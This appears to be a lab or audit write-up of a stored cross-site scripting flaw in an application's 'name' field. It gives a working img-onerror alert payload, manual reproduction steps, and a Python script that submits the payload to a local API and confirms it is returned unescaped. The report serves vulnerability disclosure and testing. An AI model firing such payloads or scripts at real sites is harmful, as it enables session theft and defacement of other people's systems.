

## 🔒 **Issue 5: XSS Vulnerability in `name` Field**

---

### 📝 **Problem Summary**

A **stored Cross-Site Scripting (XSS)** vulnerability exists in the application’s `name` field, allowing attackers to inject and persist malicious JavaScript. This vulnerability poses a high security risk as it enables execution of arbitrary code in the browsers of users viewing the `/results` page.

---

### 🎯 **Goal**

- Demonstrate the XSS vulnerability with a real payload
    
- Build a Python script that programmatically:
    
    - Submits the XSS payload
        
    - Confirms it is stored and returned unescaped
        

---

## ✅ **Part 1: Manual XSS Demonstration**

---

### 🔍 **Vulnerable Field**

- `name` field on the `/new` submission form
    

### 🧪 **Payload Used**

`<img src=x onerror="alert('XSS')">`

### 📌 **Steps Taken**

1. Navigated to `/new` page.
    
2. Submitted the above payload in the "Full Name" field.
    
3. Navigated to `/results` page.
    
4. **Observed a JavaScript `alert('XSS')` popup**, confirming script execution.
    

### 📸 **Evidence**

- _(Insert screenshot of the alert popup and the table row showing the payload rendered)_
    

### 🔐 **Impact**

- This is a **stored XSS** — the payload persists in the database and affects every user who visits `/results`.
    
- Could be used to:
    
    - Steal cookies/session tokens
        
    - Deface content
        
    - Launch phishing attacks from inside the app
        

---

## ✅ **Part 2: Automated XSS Detection Script**

---

### 🧠 **Purpose**

To simulate an attacker or security tool automatically detecting the vulnerability via the backend API.

---

### 📁 Script: `detect_xss.py`

```
import requests

BACKEND_URL = "http://127.0.0.1:5615/api/1.0"
PAYLOAD = '<img src=x onerror="alert(\'XSS\')">'
HEADERS = { "Content-Type": "application/json" }

def submit_payload():
    data = {
        "name": PAYLOAD,
        "type": "Laptop"
    }
    response = requests.post(f"{BACKEND_URL}/new", json=data, headers=HEADERS)
    if response.status_code == 200:
        print("[+] Payload submitted successfully.")
    else:
        print(f"[-] Failed to submit payload: {response.status_code}")
        exit(1)

def check_payload():
    response = requests.get(f"{BACKEND_URL}/results", headers=HEADERS)
    if response.status_code != 200:
        print("[-] Failed to fetch results.")
        return

    results = response.json().get("results", [])
    for entry in results:
        if PAYLOAD in entry.get("name", ""):
            print("[!] Potential XSS detected:")
            print(f"    - ID: {entry.get('_id')}")
            print(f"    - Name: {entry.get('name')}")
            print("[!] Payload is stored and returned unescaped.")
            return

    print("[-] XSS payload not found in results.")

if __name__ == "__main__":
    submit_payload()
    check_payload()

```

---

### ▶️ **Execution**

`python3 detect_xss.py`

### ✅ **Script Behavior**

- Sends malicious XSS payload to `/api/1.0/new`
    
- Retrieves results from `/api/1.0/results`
    
- Scans for the raw payload in the `name` field
    
- Confirms stored XSS if found
    

---

### 🧾 **Output Example**

```
┌──(kali㉿kali)-[~/Desktop/TechA/dev-lab-main]
└─$ python3 xss-detect.py 
[+] Payload submitted successfully.
[!] Potential XSS detected:
    - ID: 696263e5d89655eb4e9d68aa
    - Name: <img src=x onerror="alert('XSS')">
[!] Payload is stored and returned unescaped.

```


